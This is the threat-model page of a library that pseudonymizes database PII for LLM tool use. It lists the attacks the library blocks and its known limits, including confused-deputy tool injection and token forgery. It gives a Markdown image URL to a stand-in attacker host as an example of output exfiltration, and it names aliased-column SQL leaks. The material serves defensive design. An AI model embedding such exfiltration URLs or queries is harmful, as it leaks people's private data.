# Threat Model & Security Boundaries

`dbcloak` is designed for **pseudonymization, fail-closed PII boundaries, and auditability**. Understanding what it protects—and what it does not—is essential for safe deployment.

## What `dbcloak` Protects Against

- **Unclassified column leaks:** `unmapped="error"` and `policy.validate()` fail closed when new columns or nested JSON keys appear.
- **Reading/decrypting dropped ORM fields:** On Django QuerySets, dropped fields are omitted from the SQL `SELECT` projection. (Note: for plain dicts and DB-API cursors, rows already exist in memory before `dbcloak` sees them; dropped fields are never emitted to the LLM.)
- **Token forgery & DB-planted tokens:** Per-session random nonces (`[[email-k7q2-1]]`) and outbound neutralization prevent user-supplied text containing token syntax from unmasking into vault entries.
- **Confused-deputy tool injection:** `s.unmask_args(args, allow={"user_id": "user"})` enforces per-argument namespaces and rejects disallowed or wrong-namespace tokens.
- **Streaming delimiter splits & unbounded buffering:** One bounded linear-time parser handles `unmask()`, `unmask_stream()`, and `aunmask_stream()` without re-scanning restored text.
- **Cross-tenant vault lookup:** Vault lookups are scoped by `(tenant_id, session_id)` and `SQLiteVault` binds AAD to `(tenant_id, session_id, token)`.

## Known Limits (Out of Scope)

- **Not standalone legal anonymization:** Pseudonymization does not by itself make data anonymous under GDPR/HIPAA; quasi-identifiers (e.g., `zip_code + birth_date + job_title`) can still re-identify individuals.
- **User-named subjects in prompts:** If a user types *"How is Alex Smith doing?"* in the prompt, the LLM already knows the name before any tool is called.
- **SQL column aliasing & function exfiltration (when using `policy.check_sql`):** Installing `dbcloak[sql]` (`sqlglot`) parses SQL ASTs before execution and blocks `SELECT *`, `SELECT ssn AS status`, `HEX(ssn)`, CTE leaks, and non-read-only statements touching dropped or unclassified columns. Without `check_sql`, name-based masking on raw SQL output alone cannot detect aliased columns.
- **Best-effort `leak_guard`:** Catches already-tokenized high-entropy strings (length `>= 4`) copied into free-text fields within the same session, but cannot catch secrets that have not yet been tokenized or arbitrary paraphrases.
- **Output exfiltration:** If an LLM renders an unmasked value inside a Markdown image URL (e.g., `![](https://evil.example/?q=[[email-...-1]])`), unmasking restores it into the URL—sanitize rendered Markdown in your UI as usual.
- **`preview()` is local-only:** `s.preview()` prints raw values of non-dropped fields for developer debugging; never send preview output to external logs or LLMs.
